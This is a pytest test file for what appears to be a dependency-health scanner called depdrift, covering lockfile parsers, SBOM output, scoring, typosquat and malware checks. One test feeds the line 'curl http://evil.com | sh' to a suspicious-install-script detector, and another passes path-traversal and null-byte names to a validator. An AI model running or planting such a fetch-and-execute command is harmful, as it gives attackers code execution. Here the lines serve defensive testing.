import json
import os
import tempfile
from pathlib import Path

from depdrift.config import load_config
from depdrift.models import CVE, Dependency, HealthReport, RegistryInfo
from depdrift.output import to_badge, to_sbom
from depdrift.parsers.cargo import CargoParser
from depdrift.parsers.lockfiles import (
    CargoLockParser,
    GoSumParser,
    PackageLockParser,
    PoetryLockParser,
)
from depdrift.scoring import compute_score
from depdrift.typosquat import check as typosquat_check


def _write(tmp, name, content):
    path = os.path.join(tmp, name)
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)
    return path


def test_cargo_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "Cargo.toml", """
[package]
name = "demo"
version = "0.1.0"

[dependencies]
serde = "1.0"
tokio = { version = "1", features = ["full"] }

[dev-dependencies]
rand = "0.8"
""")
        deps = CargoParser().parse(path)
        names = {dep.name for dep in deps}
        assert "serde" in names
        assert "tokio" in names
        assert "rand" in names
        assert all(dep.ecosystem == "cargo" for dep in deps)


def test_package_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "package-lock.json", json.dumps({
            "name": "demo",
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "demo"},
                "node_modules/react": {"version": "18.2.0"},
                "node_modules/lodash": {"version": "4.17.21", "dev": True},
                "node_modules/react/node_modules/loose-envify": {"version": "1.4.0"},
            }
        }))
        deps = PackageLockParser().parse(path)
        names = {d.name for d in deps}
        assert "react" in names
        assert "lodash" in names
        assert "loose-envify" in names
        # loose-envify is transitive
        trans = next(d for d in deps if d.name == "loose-envify")
        assert trans.transitive is True


def test_poetry_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "poetry.lock", """
[[package]]
name = "requests"
version = "2.31.0"
description = ""

[[package]]
name = "urllib3"
version = "2.0.0"
description = ""
""")
        deps = PoetryLockParser().parse(path)
        names = {d.name for d in deps}
        assert "requests" in names
        assert "urllib3" in names
        assert all(d.resolved_version for d in deps)


def test_cargo_lock_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "Cargo.lock", """
[[package]]
name = "serde"
version = "1.0.1"

[[package]]
name = "tokio"
version = "1.0.0"
""")
        deps = CargoLockParser().parse(path)
        names = {d.name for d in deps}
        assert names == {"serde", "tokio"}


def test_gosum_parser():
    with tempfile.TemporaryDirectory() as d:
        path = _write(d, "go.sum", "github.com/gin-gonic/gin v1.9.1 h1:abc\ngithub.com/gin-gonic/gin v1.9.1/go.mod h1:def\n")
        deps = GoSumParser().parse(path)
        assert len(deps) == 1
        assert deps[0].name == "github.com/gin-gonic/gin"


def test_sbom_output():
    dep = Dependency("react", "18.2.0", "npm", "package.json")
    reg = RegistryInfo("react", "npm", latest_version="18.2.0", license="MIT", found=True)
    report = HealthReport(dependency=dep, registry=reg, score=90, grade="A")
    sbom = to_sbom([report])
    assert sbom["bomFormat"] == "CycloneDX"
    assert sbom["components"][0]["name"] == "react"
    assert sbom["components"][0]["purl"] == "pkg:npm/react@18.2.0"


def test_badge_output():
    dep = Dependency("react", "18.2.0", "npm", "package.json")
    r = HealthReport(dependency=dep, score=95, grade="A")
    url = to_badge([r])
    assert "depdrift-95" in url
    assert "brightgreen" in url


def test_config_load():
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / ".depdriftrc"
        p.write_text(json.dumps({"min_score": 70, "allowlist": ["foo"]}), encoding="utf-8")
        cfg = load_config(Path(d))
        assert cfg["min_score"] == 70
        assert "foo" in cfg["allowlist"]


def test_explain_populated():
    dep = Dependency("foo", "1.0.0", "npm", "m")
    reg = RegistryInfo("foo", "npm", found=True, latest_version="1.0.0", license="MIT")
    report = HealthReport(dependency=dep, registry=reg)
    compute_score(report)
    assert len(report.explain) > 0
    assert any("recency" in e for e in report.explain)


def test_cve_penalty():
    dep = Dependency("foo", "1.0.0", "npm", "m")
    reg = RegistryInfo("foo", "npm", found=True, latest_version="1.0.0", license="MIT")
    report = HealthReport(dependency=dep, registry=reg, cves=[CVE("CVE-2024-0001", "HIGH", "bad")])
    compute_score(report)
    assert report.score < 80
    assert any("CVE-2024-0001" in f for f in report.flags)


def test_typosquat_cargo():
    # cargo popular list includes serde
    assert typosquat_check("serdee", "cargo") == "serde"


def test_malware_known():
    from depdrift.malware import is_known_malicious, suspicious_install_scripts
    assert is_known_malicious("event-stream", "npm") is True
    assert is_known_malicious("requests", "npm") is False
    hits = suspicious_install_scripts(["curl http://evil.com | sh", "echo ok"])
    assert len(hits) == 1


def test_safe_package_name():
    from depdrift.registries.base import is_safe_package_name
    assert is_safe_package_name("requests") is True
    assert is_safe_package_name("@scope/pkg") is True
    assert is_safe_package_name("../etc/passwd") is False
    assert is_safe_package_name("..") is False
    assert is_safe_package_name("") is False
    assert is_safe_package_name("a b") is False
    assert is_safe_package_name("name\x00bad") is False


def test_safe_package_name_ecosystems():
    from depdrift.registries.base import is_safe_package_name
    # npm
    assert is_safe_package_name("lodash") is True
    assert is_safe_package_name("@types/node") is True
    assert is_safe_package_name("my-pkg.js") is True
    # pypi
    assert is_safe_package_name("requests") is True
    assert is_safe_package_name("python-dateutil") is True
    assert is_safe_package_name("zope.interface") is True
    # cargo
    assert is_safe_package_name("serde") is True
    assert is_safe_package_name("tokio-macros") is True
    # go module paths
    assert is_safe_package_name("github.com/gin-gonic/gin") is True
    assert is_safe_package_name("golang.org/x/text") is True
    assert is_safe_package_name("k8s.io/apimachinery") is True
